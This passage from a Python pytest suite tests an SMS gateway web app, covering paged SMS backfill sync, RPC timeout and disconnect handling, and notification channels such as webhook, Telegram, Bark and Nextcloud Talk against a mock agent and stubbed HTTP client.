        assert [c["payload"]["before_ts"] for c in cmds] == [0, base + 400_000, base + 200_000]
        assert auth.get("/api/v1/sms").json()["total"] == 5

        # Exactly ONE audit row per sync call (two calls total: initial + backfill)
        sync_audits = [e for e in auth.get("/api/v1/audit?category=sms").json()["events"] if e["action"] == "sync_sms"]
        assert len(sync_audits) == 2
        assert "pages=3" in (sync_audits[0]["detail"] or "")

    def test_sync_sms_backfill_respects_max_pages_and_loop_guards(self, auth, agent, monkeypatch, tmp_path):
        from app.config import ConfigError, load_settings

        # Env var GATEWAY_SMS_BACKFILL_MAX_PAGES is read into Settings and clamped 1..200
        assert load_settings(data_dir=tmp_path / "d1", testing=True).sms_backfill_max_pages == 20
        monkeypatch.setenv("GATEWAY_SMS_BACKFILL_MAX_PAGES", "7")
        assert load_settings(data_dir=tmp_path / "d2", testing=True).sms_backfill_max_pages == 7
        monkeypatch.setenv("GATEWAY_SMS_BACKFILL_MAX_PAGES", "  ")
        assert load_settings(data_dir=tmp_path / "d3", testing=True).sms_backfill_max_pages == 20
        monkeypatch.setenv("GATEWAY_SMS_BACKFILL_MAX_PAGES", "0")
        assert load_settings(data_dir=tmp_path / "d4", testing=True).sms_backfill_max_pages == 1
        monkeypatch.setenv("GATEWAY_SMS_BACKFILL_MAX_PAGES", "999")
        assert load_settings(data_dir=tmp_path / "d5", testing=True).sms_backfill_max_pages == 200
        monkeypatch.setenv("GATEWAY_SMS_BACKFILL_MAX_PAGES", "not-an-int")
        with pytest.raises(ConfigError):
            load_settings(data_dir=tmp_path / "d6", testing=True)
        monkeypatch.delenv("GATEWAY_SMS_BACKFILL_MAX_PAGES", raising=False)

        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15550001", "body": f"p {i}", "ts": base + i * 10_000}
            for i in range(1, 6)
        ]
        auth.app.state.settings.sms_backfill_max_pages = 2
        res = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert res["pages"] == 2 and res["fetched"] == 4 and res["has_more"] is True
        assert res["next_before_ts"] == base + 20_000 and res["next_before_id"] == 2

        # Guard against non-decreasing before_ts (infinite loop protection)
        auth.app.state.settings.sms_backfill_max_pages = 10
        monkeypatch.setattr(
            agent,
            "_cmd_sync_sms",
            lambda _p: {
                "messages": [{"system_sms_id": 99, "direction": "in", "slot_index": 0,
                              "address": "+199", "body": "stuck", "ts": base}],
                "has_more": True,
                "oldest_ts": base,
                "oldest_id": 99,
            },
        )
        stuck = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert stuck["pages"] == 2 and stuck["has_more"] is False

        # Guard against empty page with has_more=True
        monkeypatch.setattr(agent, "_cmd_sync_sms", lambda _p: {"messages": [], "has_more": True})
        empty = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert empty["pages"] == 1 and empty["fetched"] == 0 and empty["has_more"] is False

    def test_sync_sms_backfill_resumes_past_max_pages(self, auth, agent):
        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": f"+1555000{i}", "body": f"msg {i}", "ts": base + i * 10_000}
            for i in range(1, 10)
        ]
        auth.app.state.settings.sms_backfill_max_pages = 2  # 2 * 2 = 4 per full call

        r1 = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert r1["pages"] == 2 and r1["inserted"] == 4 and r1["has_more"] is True
        assert r1["next_before_ts"] == base + 60_000 and r1["next_before_id"] == 6

        r2 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 2, "full": True, "before_ts": r1["next_before_ts"], "before_id": r1["next_before_id"]},
        ).json()
        assert r2["pages"] == 2 and r2["inserted"] == 4 and r2["has_more"] is True
        assert r2["next_before_ts"] == base + 20_000 and r2["next_before_id"] == 2

        r3 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 2, "full": True, "before_ts": r2["next_before_ts"], "before_id": r2["next_before_id"]},
        ).json()
        assert r3["pages"] == 1 and r3["inserted"] == 1 and r3["has_more"] is False
        assert r3["next_before_ts"] == base + 10_000 and r3["next_before_id"] == 1
        assert auth.get("/api/v1/sms").json()["total"] == 9

    def test_sync_sms_composite_cursor_preserves_same_ms_ties(self, auth, agent):
        base = 1_796_000_000_000
        same_ms = base + 50_000
        # 5 messages sharing the exact same millisecond + 1 older + 1 newer
        agent.sms_history = [
            {"system_sms_id": 1, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15550001", "body": "oldest", "ts": base + 10_000},
            *[
                {"system_sms_id": sid, "direction": "in", "slot_index": 0, "sub_id": 2,
                 "address": f"+1555000{sid}", "body": f"tie {sid}", "ts": same_ms}
                for sid in range(2, 7)
            ],
            {"system_sms_id": 7, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15550007", "body": "newest", "ts": base + 90_000},
        ]
        # Page by page with before_ts/before_id (limit=2 splits ties across boundaries)
        p1 = auth.post("/api/v1/sms/sync", json={"limit": 2, "before_ts": base + 200_000}).json()
        assert p1["inserted"] == 2 and p1["has_more"] is True
        assert (p1["next_before_ts"], p1["next_before_id"]) == (same_ms, 6)

        p2 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 2, "before_ts": p1["next_before_ts"], "before_id": p1["next_before_id"]},
        ).json()
        assert p2["inserted"] == 2 and p2["has_more"] is True
        assert (p2["next_before_ts"], p2["next_before_id"]) == (same_ms, 4)

        p3 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 2, "before_ts": p2["next_before_ts"], "before_id": p2["next_before_id"]},
        ).json()
        assert p3["inserted"] == 2 and p3["has_more"] is True
        assert (p3["next_before_ts"], p3["next_before_id"]) == (same_ms, 2)

        p4 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 2, "before_ts": p3["next_before_ts"], "before_id": p3["next_before_id"]},
        ).json()
        assert p4["inserted"] == 1 and p4["has_more"] is False
        assert auth.get("/api/v1/sms").json()["total"] == 7

        # Full backfill must also collect all 7 without skipping ties
        auth.app.state.db.execute("DELETE FROM sms_messages")
        full = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert full["inserted"] == 7 and full["fetched"] == 7 and full["has_more"] is False
        assert auth.get("/api/v1/sms").json()["total"] == 7

    def test_sync_sms_full_with_before_ts_and_since_ts(self, auth, agent):
        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": f"+1555000{i}", "body": f"range {i}", "ts": base + i * 100_000}
            for i in range(1, 7)
        ]
        # full=True + before_ts>0 runs multi-page backfill starting below before_ts (ids 1..4)
        res1 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 2, "full": True, "before_ts": base + 500_000},
        ).json()
        assert res1["pages"] == 2 and res1["inserted"] == 4 and res1["has_more"] is False
        bodies1 = {m["body"] for m in auth.get("/api/v1/sms").json()["messages"]}
        assert bodies1 == {"range 1", "range 2", "range 3", "range 4"}

        # full=True + since_ts>0 bounds lower end (ids 5..6)
        auth.app.state.db.execute("DELETE FROM sms_messages")
        res2 = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 1, "full": True, "since_ts": base + 500_000},
        ).json()
        assert res2["pages"] == 2 and res2["inserted"] == 2 and res2["has_more"] is False
        bodies2 = {m["body"] for m in auth.get("/api/v1/sms").json()["messages"]}
        assert bodies2 == {"range 5", "range 6"}

    def test_sync_sms_legacy_agent_omitting_has_more_and_oldest(self, auth, agent, monkeypatch):
        base = 1_796_000_000_000
        legacy_msgs = [
            {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": f"+1555{i}", "body": f"leg {i}", "ts": base + i * 10_000}
            for i in range(1, 4)
        ]
        # Case A: legacy agent omits has_more and oldest_* and ignores before_ts
        monkeypatch.setattr(agent, "_cmd_sync_sms", lambda _p: {"messages": legacy_msgs})
        r1 = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert r1["pages"] == 1 and r1["inserted"] == 3 and r1["has_more"] is False
        assert r1["next_before_ts"] == base + 10_000 and r1["next_before_id"] == 0
        assert auth.get("/api/v1/sms").json()["total"] == 3

        # Case B: legacy agent omits oldest_* but returns has_more=True and ignores before_ts
        monkeypatch.setattr(agent, "_cmd_sync_sms", lambda _p: {"messages": legacy_msgs, "has_more": True})
        r2 = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert r2["pages"] == 2 and r2["inserted"] == 0 and r2["has_more"] is False
        assert auth.get("/api/v1/sms").json()["total"] == 3

        # Case C: legacy agent respects before_ts only (omits oldest_*, ignores before_id)
        def _legacy_before_only(p):
            bt = int(p.get("before_ts") or 0)
            subset = [m for m in legacy_msgs if bt <= 0 or m["ts"] < bt]
            desc = sorted(subset, key=lambda m: m["ts"], reverse=True)
            page = list(reversed(desc[:2]))
            return {"messages": page, "has_more": len(desc) > 2}

        auth.app.state.db.execute("DELETE FROM sms_messages")
        monkeypatch.setattr(agent, "_cmd_sync_sms", _legacy_before_only)
        r3 = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert r3["pages"] == 2 and r3["inserted"] == 3 and r3["has_more"] is False
        cmds = agent.commands_of("sync_sms")
        assert cmds[-1]["payload"]["before_id"] == 0

    def test_sync_sms_protocol_violating_agent_filtered_and_safe(self, auth, agent, monkeypatch):
        base = 1_796_000_000_000
        calls = {"n": 0}

        def _bad_agent(payload):
            calls["n"] += 1
            if calls["n"] == 1:
                return {
                    "messages": [
                        "not-a-dict",
                        {"system_sms_id": 10, "direction": "in", "address": "+1", "body": "bad ts", "ts": "oops"},
                        {"system_sms_id": 11, "direction": "in", "address": "+1", "body": "none ts", "ts": None},
                        {"system_sms_id": 12, "direction": "in", "address": "+1", "body": "bool ts", "ts": True},
                        {"system_sms_id": 13, "direction": "in", "address": "+1", "body": "neg ts", "ts": -5},
                        {"system_sms_id": 14, "direction": "in", "address": "+1", "body": "too new", "ts": base + 999_000},
                        {"system_sms_id": 15, "direction": "in", "address": "+1", "body": "valid", "ts": base + 100_000},
                    ],
                    "has_more": True,
                    "oldest_ts": base + 100_000,
                    "oldest_id": 15,
                }
            # Page 2 returns only rows violating the cursor bound with has_more=True
            return {
                "messages": [
                    {"system_sms_id": 16, "direction": "in", "address": "+1", "body": "newer", "ts": base + 500_000},
                    {"system_sms_id": 15, "direction": "in", "address": "+1", "body": "equal", "ts": base + 100_000},
                ],
                "has_more": True,
                "oldest_ts": base + 100_000,
                "oldest_id": 15,
            }

        monkeypatch.setattr(agent, "_cmd_sync_sms", _bad_agent)
        res = auth.post(
            "/api/v1/sms/sync",
            json={"limit": 5, "full": True, "before_ts": base + 200_000},
        )
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["inserted"] == 1 and body["fetched"] == 1 and body["has_more"] is False
        rows = auth.get("/api/v1/sms").json()["messages"]
        assert [r["body"] for r in rows] == ["valid"]

    def test_sync_sms_mid_backfill_failure_keeps_committed_pages_and_writes_audit(self, auth, client, monkeypatch):
        import contextlib

        base = 1_796_000_000_000
        # Case 1: AgentTimeout on page 2
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            mock = MockAgent(ws).start()
            assert _wait(lambda: client.app.state.hub.connected)
            calls = {"n": 0}
            orig_cmd = mock._cmd_sync_sms
            mock.sms_history = [
                {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
                 "address": f"+1555{i}", "body": f"mid {i}", "ts": base + i * 10_000}
                for i in range(1, 5)
            ]

            def _timeout_on_second(payload):
                calls["n"] += 1
                if calls["n"] >= 2:
                    time.sleep(0.6)
                return orig_cmd(payload)

            monkeypatch.setattr(mock, "_cmd_sync_sms", _timeout_on_second)
            old_timeout = client.app.state.settings.default_rpc_timeout
            client.app.state.settings.default_rpc_timeout = 0.25
            try:
                res = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True})
                assert res.status_code == 504
                assert res.json()["code"] == "AGENT_TIMEOUT"
                assert auth.get("/api/v1/sms").json()["total"] == 2
                audits = [e for e in auth.get("/api/v1/audit?category=sms").json()["events"] if e["action"] == "sync_sms"]
                assert audits and audits[0]["status"] == "failed"
                assert "回补历史短信中断" in audits[0]["message"]
                assert f"next_before_ts={base + 30_000}" in (audits[0]["detail"] or "")
            finally:
                client.app.state.settings.default_rpc_timeout = old_timeout
                mock.stop()

        # Case 2: AgentDisconnected on page 2
        auth.app.state.db.execute("DELETE FROM sms_messages")
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            mock2 = MockAgent(ws).start()
            assert _wait(lambda: client.app.state.hub.connected)
            calls2 = {"n": 0}
            orig_cmd2 = mock2._cmd_sync_sms
            mock2.sms_history = [
                {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
                 "address": f"+1555{i}", "body": f"dc {i}", "ts": base + i * 10_000}
                for i in range(1, 5)
            ]

            def _disconnect_on_second(payload):
                calls2["n"] += 1
                if calls2["n"] >= 2:
                    with contextlib.suppress(Exception):
                        mock2.ws.close()
                    raise RuntimeError("socket dropped")
                return orig_cmd2(payload)

            monkeypatch.setattr(mock2, "_cmd_sync_sms", _disconnect_on_second)
            res2 = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True})
            assert res2.status_code in (502, 503)
            assert auth.get("/api/v1/sms").json()["total"] == 2
            audits2 = [e for e in auth.get("/api/v1/audit?category=sms").json()["events"] if e["action"] == "sync_sms"]
            assert audits2 and audits2[0]["status"] == "failed"
            mock2.stop()

    def test_sync_sms_validation_422_and_ws_broadcast_payload(self, auth, agent):
        for bad in (
            {"before_ts": -1},
            {"before_id": -1},
            {"since_ts": 1000, "before_ts": 1000},
            {"since_ts": 2000, "before_ts": 1000},
            {"limit": 0},
            {"limit": 501},
        ):
            r = auth.post("/api/v1/sms/sync", json=bad)
            assert r.status_code == 422, (bad, r.text)
            assert r.json()["code"] == "VALIDATION_ERROR"

        r_label = auth.post("/api/v1/sms/sync", json={"before_ts": -5})
        assert "截止时间" in r_label.json()["error"]
        r_id_label = auth.post("/api/v1/sms/sync", json={"before_id": -5})
        assert "截止消息 ID" in r_id_label.json()["error"]

        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": 1, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+1555", "body": "ws evt", "ts": base},
        ]
        with auth.websocket_connect("/ws/ui") as ui:
            ui.receive_json()  # initial status
            res = auth.post("/api/v1/sms/sync", json={"limit": 10, "full": True})
            assert res.status_code == 200
            seen = []
            assert _wait(
                lambda: (seen.append(ui.receive_json()), any(e["type"] == "sms_synced" for e in seen))[-1],
                timeout=5,
            )
            evt = [e for e in seen if e["type"] == "sms_synced"][-1]["payload"]
            for key in ("inserted", "merged", "fetched", "since_ts", "pages", "has_more", "next_before_ts", "next_before_id"):
                assert key in evt, (key, evt)
            assert evt["inserted"] == 1 and evt["next_before_ts"] == base and evt["next_before_id"] == 1

    def test_sync_sms_backfill_marks_incoming_read_while_incremental_keeps_unread(self, auth, agent):
        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": 1, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15551", "body": "old 1", "ts": base + 100_000},
            {"system_sms_id": 2, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15552", "body": "old 2", "ts": base + 200_000},
            {"system_sms_id": 3, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15553", "body": "fresh", "ts": base + 500_000},
        ]
        # Incremental sync keeps fresh incoming message unread
        auth.post("/api/v1/sms/sync", json={"limit": 1, "since_ts": 0})
        assert auth.get("/api/v1/status").json()["counts"]["sms_unread"] == 1

        # Single-page before_ts backfill marks historical incoming row read=1
        auth.post("/api/v1/sms/sync", json={"limit": 1, "before_ts": base + 500_000})
        assert auth.get("/api/v1/status").json()["counts"]["sms_unread"] == 1

        # Full backfill also marks historical incoming row read=1
        auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True})
        assert auth.get("/api/v1/sms").json()["total"] == 3
        assert auth.get("/api/v1/status").json()["counts"]["sms_unread"] == 1
        rows = {m["body"]: m["read"] for m in auth.get("/api/v1/sms").json()["messages"]}
        assert rows == {"fresh": 0, "old 2": 1, "old 1": 1}

    def test_webui_has_sms_backfill_button(self, client):
        html = client.get("/").text
        js = client.get("/static/app.js").text
        assert 'id="sms-sync"' in html
        assert 'id="sms-backfill"' in html
        assert 'id="sms-backfill-reset"' in html
        assert "回补更早历史" in html
        assert "清除回补进度" in html
        assert "asgw.smsBackfillCursor" in js
        assert "API_TIMEOUT_SMS_SYNC = 60000" in js
        assert 'path.startsWith("/api/v1/sms/sync")' in js
        assert "SMS_BACKFILL_MAX_PAGES = 40" in js
        assert "smsReqId" in js
        assert "smsSyncBusy" in js
        assert "回补中… 第" in js

    def test_send_sms_records_outgoing(self, auth, agent):
        agent.clear_commands()
        res = auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+15550001111", "body": "Keepalive"})
        assert res.status_code == 200, res.text
        assert res.json()["data"] == {"sent": True, "slot_index": 0, "sub_id": 2, "parts": 1}
        cmd = agent.commands_of("send_sms")[0]
        assert cmd["payload"] == {"slot_index": 0, "to": "+15550001111", "body": "Keepalive"}
        out = auth.get("/api/v1/sms?direction=out").json()["messages"]
        assert len(out) == 1 and out[0]["address"] == "+15550001111"
        audit = auth.get("/api/v1/audit?category=sms").json()["events"]
        assert any(e["action"] == "send_sms" and e["status"] == "ok" for e in audit)

    def test_send_sms_failure_not_recorded_as_sent(self, auth, agent):
        agent.fail_next["send_sms"] = ("SMS_PERMISSION_DENIED", "SMS_DENIED")
        res = auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+15550002222", "body": "x"})
        assert res.status_code == 502
        assert res.json()["code"] == "SMS_DENIED"
        assert auth.get("/api/v1/sms?direction=out").json()["total"] == 0
        audit = auth.get("/api/v1/audit?category=sms").json()["events"]
        assert audit[0]["status"] == "failed"

    def test_sms_filters_and_paging(self, auth, agent):
        now = int(time.time() * 1000)
        agent.sms_history = [
            {"system_sms_id": i, "direction": "in", "slot_index": i % 2, "sub_id": 2,
             "address": f"+1555000{i:04d}", "body": f"验证码 {i}" if i % 2 else "广告", "ts": now - i * 1000}
            for i in range(10)
        ]
        auth.post("/api/v1/sms/sync", json={"limit": 100, "since_ts": 0})
        assert auth.get("/api/v1/sms").json()["total"] == 10
        assert auth.get("/api/v1/sms?slot_index=1").json()["total"] == 5
        assert auth.get("/api/v1/sms?search=验证码").json()["total"] == 5
        page = auth.get("/api/v1/sms?limit=4&offset=8").json()
        assert len(page["messages"]) == 2 and page["total"] == 10

    def test_sms_validation(self, auth, agent):
        assert auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "", "body": "x"}).status_code == 422
        assert auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+1", "body": "   "}).status_code == 422


class TestRpcFailures:
    def test_rpc_timeout(self, auth, client):
        from app.ws_hub import AgentTimeout

        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            mock = MockAgent(ws)  # NOT started: stays silent, never answers commands
            hub = client.app.state.hub
            assert _wait(lambda: hub.connected)
            started = time.time()

            async def call():
                try:
                    await hub.send_command("get_status", {}, timeout=0.3)
                except AgentTimeout as exc:
                    return exc
                return None

            exc = client.portal.call(call)
            elapsed = time.time() - started
            assert isinstance(exc, AgentTimeout)
            assert 0.25 <= elapsed < 3
            assert "get_status" in str(exc)
            assert hub.status_snapshot()["pending_commands"] == 0
            # an expired request id arriving late is ignored, not fatal
            hub._pending.clear()  # noqa: SLF001
            mock.send("response", {"ok": True, "data": {}}, msg_id="late-and-unknown")
            time.sleep(0.1)

    def test_rpc_offline(self, auth, client):
        from app.ws_hub import AgentOffline

        async def call():
            try:
                await client.app.state.hub.send_command("get_status", {})
            except AgentOffline:
                return True
            return False

        assert asyncio.run(call()) is True
        res = auth.post("/api/v1/status/refresh")
        assert res.status_code == 503 and res.json()["code"] == "AGENT_OFFLINE"

    def test_rpc_disconnect_fails_pending(self, client):
        """A server-side hub.close() must reject in-flight RPCs immediately."""
        hub = client.app.state.hub
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            mock = MockAgent(ws)  # silent agent, socket kept open on the client side
            assert _wait(lambda: hub.connected)

            async def call():
                task = asyncio.ensure_future(hub.send_command("get_status", {}, timeout=10))
                await asyncio.sleep(0.05)
                assert hub.status_snapshot()["pending_commands"] == 1
                await hub.close()  # server shuts the agent socket
                try:
                    await asyncio.wait_for(task, timeout=3)
                except Exception as exc:  # noqa: BLE001
                    return exc
                return None

            exc = client.portal.call(call)
            assert isinstance(exc, AgentDisconnected)
            assert hub.connected is False
            mock.stop()

    def test_unknown_response_id_ignored(self, client, agent):
        agent.send("response", {"ok": True, "data": {}}, msg_id="does-not-exist")
        time.sleep(0.1)
        assert client.app.state.hub.connected is True

    def test_send_command_respects_per_command_timeouts(self, client):
        import inspect
        from app.ws_hub import COMMAND_TIMEOUTS, ConnectionHub

        sig = inspect.signature(ConnectionHub.send_command)
        assert sig.parameters["timeout"].default is None

        hub = client.app.state.hub
        assert hub._rpc_timeout("enable_profile", None) == COMMAND_TIMEOUTS["enable_profile"] == 90.0
        assert hub._rpc_timeout("download_profile", None) == COMMAND_TIMEOUTS["download_profile"] == 300.0
        assert hub._rpc_timeout("dial_hangup", None) == COMMAND_TIMEOUTS["dial_hangup"] == 60.0
        assert hub._rpc_timeout("call_dial", None) == COMMAND_TIMEOUTS["call_dial"] == 30.0
        assert hub._rpc_timeout("micro_data_ping", None) == COMMAND_TIMEOUTS["micro_data_ping"] == 45.0
        assert hub._rpc_timeout("sync_sms", None) == 45.0
        assert hub._rpc_timeout("enable_profile", 0.5) == 0.5

        # Changing settings.default_rpc_timeout applies to commands without a COMMAND_TIMEOUTS entry
        client.app.state.settings.default_rpc_timeout = 0.25
        assert hub._rpc_timeout("get_status", None) == 0.25
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            MockAgent(ws)  # silent
            assert _wait(lambda: hub.connected)

            async def call():
                try:
                    await hub.send_command("get_status", {})
                except Exception as exc:  # noqa: BLE001
                    return exc
                return None

            exc = client.portal.call(call)
            assert type(exc).__name__ == "AgentTimeout"
            assert "0.25s" in str(exc)

    def test_garbage_frames_ignored(self, client, agent):
        agent.ws.send_text("not json")
        agent.ws.send_text(json.dumps({"type": "mystery", "payload": {}}))
        agent.ws.send_text(json.dumps({"type": "hello", "payload": {"slots": "bad"}}))
        time.sleep(0.15)
        assert client.app.state.hub.connected is True

    def test_send_command_respects_per_command_timeouts(self, client):
        import inspect
        from app.ws_hub import COMMAND_TIMEOUTS, ConnectionHub

        sig = inspect.signature(ConnectionHub.send_command)
        assert sig.parameters["timeout"].default is None

        hub = client.app.state.hub
        assert hub._rpc_timeout("enable_profile", None) == COMMAND_TIMEOUTS["enable_profile"] == 90.0
        assert hub._rpc_timeout("download_profile", None) == COMMAND_TIMEOUTS["download_profile"] == 300.0
        assert hub._rpc_timeout("dial_hangup", None) == COMMAND_TIMEOUTS["dial_hangup"] == 60.0
        assert hub._rpc_timeout("call_dial", None) == COMMAND_TIMEOUTS["call_dial"] == 30.0
        assert hub._rpc_timeout("micro_data_ping", None) == COMMAND_TIMEOUTS["micro_data_ping"] == 45.0
        assert hub._rpc_timeout("sync_sms", None) == 45.0
        assert hub._rpc_timeout("enable_profile", 0.5) == 0.5

        # Changing settings.default_rpc_timeout applies to commands without a COMMAND_TIMEOUTS entry
        client.app.state.settings.default_rpc_timeout = 0.25
        assert hub._rpc_timeout("get_status", None) == 0.25
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            MockAgent(ws)  # silent
            assert _wait(lambda: hub.connected)

            async def call():
                try:
                    await hub.send_command("get_status", {})
                except Exception as exc:  # noqa: BLE001
                    return exc
                return None

            exc = client.portal.call(call)
            assert type(exc).__name__ == "AgentTimeout"
            assert "0.25s" in str(exc)


# ===========================================================================
# 4. Notification channels
# ===========================================================================
@pytest.fixture()
def mock_http(monkeypatch):
    calls: list[dict] = []

    class FakeResponse:
        def __init__(self, status_code=200, text='{"ok":true}'):
            self.status_code = status_code
            self.text = text
            self.json = lambda: json.loads(text)

    class FakeClient:
        def __init__(self, *a, **kw):
            self.kw = kw

        async def __aenter__(self):
            return self

        async def __aexit__(self, *a):
            return False

        async def request(self, method, url, json=None, headers=None, **kw):
            calls.append({"method": method, "url": url, "json": json, "headers": headers or {}})
            return FakeResponse()

    monkeypatch.setattr(notifications_mod.httpx, "AsyncClient", FakeClient)
    async def _skip_ssrf(url, *, allow_private=False):
        return None

    monkeypatch.setattr(notifications_mod, "ensure_safe_url_async", _skip_ssrf)
    return calls


class TestNotifications:
    def test_crud_webhook(self, auth):
        created = auth.post("/api/v1/notifications", json={
            "name": "我的 Webhook", "kind": "webhook", "config": {"url": "https://hooks.example.com/x"},
        })
        assert created.status_code == 200, created.text
        ch = created.json()["channel"]
        assert ch["kind"] == "webhook" and ch["enabled"] is True
        assert ch["config"]["url"] != "https://hooks.example.com/x"  # masked in list view
        listing = auth.get("/api/v1/notifications").json()
        assert [c["name"] for c in listing["channels"]] == ["我的 Webhook"]
        assert set(listing["kinds"]) == {"webhook", "telegram", "bark", "nextcloud_talk"}
        # disable via PATCH
        upd = auth.patch(f"/api/v1/notifications/{ch['id']}", json={"enabled": False}).json()
        assert upd["channel"]["enabled"] is False
        assert auth.delete(f"/api/v1/notifications/{ch['id']}").status_code == 200
        assert auth.get("/api/v1/notifications").json()["channels"] == []
        assert auth.delete(f"/api/v1/notifications/{ch['id']}").status_code == 404

    def test_all_kinds_validate_required_fields(self, auth):
        cases = [
            ("telegram", {"bot_token": "123:abc", "chat_id": "42"}),
            ("bark", {"device_key": "abc123"}),
            ("nextcloud_talk", {"server_url": "https://cloud.example.com", "username": "u",
                                "password": "p", "room_token": "abc"}),
        ]
        for kind, cfg in cases:
            res = auth.post("/api/v1/notifications", json={"name": kind, "kind": kind, "config": cfg})
            assert res.status_code == 200, (kind, res.text)
        bad = auth.post("/api/v1/notifications", json={"name": "x", "kind": "telegram", "config": {"chat_id": "1"}})
        assert bad.status_code == 422
        assert "bot_token" in bad.json()["error"].lower() or "Bot Token" in bad.json()["error"]
        unknown = auth.post("/api/v1/notifications", json={"name": "x", "kind": "pigeon", "config": {}})
        assert unknown.status_code == 422

    def test_secret_preserved_on_partial_update(self, auth, mock_http):
        ch = auth.post("/api/v1/notifications", json={
            "name": "tg", "kind": "telegram", "config": {"bot_token": "secret-token", "chat_id": "1"},
        }).json()["channel"]
        assert ch["config"]["bot_token"] != "secret-token"
        # UI sends the mask back → server keeps the stored secret
        auth.patch(f"/api/v1/notifications/{ch['id']}", json={"config": {"bot_token": "••••••••", "chat_id": "2"}})
        stored = json.loads(auth.app.state.notifier.get_row(ch["id"])["config"])
        assert stored["bot_token"] == "secret-token" and stored["chat_id"] == "2"

    def test_test_endpoint_dispatch_webhook(self, auth, mock_http):
        ch = auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/x"},
        }).json()["channel"]
        res = auth.post(f"/api/v1/notifications/{ch['id']}/test")
        assert res.status_code == 200, res.text
        assert res.json()["result"]["ok"] is True
        assert len(mock_http) == 1
        call = mock_http[0]
        assert call["method"] == "POST" and call["url"] == "https://hooks.example.com/x"
        assert "测试" in call["json"]["title"]
        row = auth.app.state.notifier.get_row(ch["id"])
        assert row["last_status"] == "ok" and row["last_sent_at"]
        assert auth.post("/api/v1/notifications/9999/test").status_code == 404

    def test_test_endpoint_failure_reported(self, auth, monkeypatch):
        ch = auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/x"},
        }).json()["channel"]

        async def boom(row, title, body):
            return {"ok": False, "status_code": 500, "error": "HTTP 500: nope"}

        monkeypatch.setattr(auth.app.state.notifier, "dispatch_row", boom)
        res = auth.post(f"/api/v1/notifications/{ch['id']}/test")
        assert res.status_code == 502
        assert "HTTP 500" in res.json()["error"]

    def test_sms_received_triggers_channel(self, auth, agent, mock_http):
        auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/x"},
        })
        agent.send_sms_received(address="+8613800000000", body="保号验证 9999", system_sms_id=555)
        assert _wait(lambda: len(mock_http) == 1, timeout=5), mock_http
        sent = mock_http[0]["json"]
        assert "+8613800000000" in sent["title"]
        assert "9999" in sent["body"]

    def test_disabled_and_muted_channels_not_notified(self, auth, agent, mock_http):
        off = auth.post("/api/v1/notifications", json={
            "name": "off", "kind": "webhook", "config": {"url": "https://h.example.com/a"}, "enabled": False,
        }).json()["channel"]
        muted = auth.post("/api/v1/notifications", json={
            "name": "muted", "kind": "webhook", "config": {"url": "https://h.example.com/b", "notify_sms": False},
        }).json()["channel"]
        assert off and muted
        agent.send_sms_received(address="+1555", body="hi", system_sms_id=777)
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        time.sleep(0.3)
        assert mock_http == []

    def test_channel_builders(self):
        from app.notifications import build_request

        m, url, body, hdr = build_request("telegram", {"bot_token": "T", "chat_id": "9"}, "标题", "内容")
        assert url.endswith("/botT/sendMessage") and body["chat_id"] == "9" and "标题" in body["text"]
        m, url, body, hdr = build_request("bark", {"device_key": "K", "server": "https://bark.day.app"}, "T", "hello world")
        assert url.startswith("https://bark.day.app/K/hello%20world") and body is None
        m, url, body, hdr = build_request(
            "nextcloud_talk",
            {"server_url": "https://nc.example.com", "room_token": "room1"},
            "T", "B",
        )
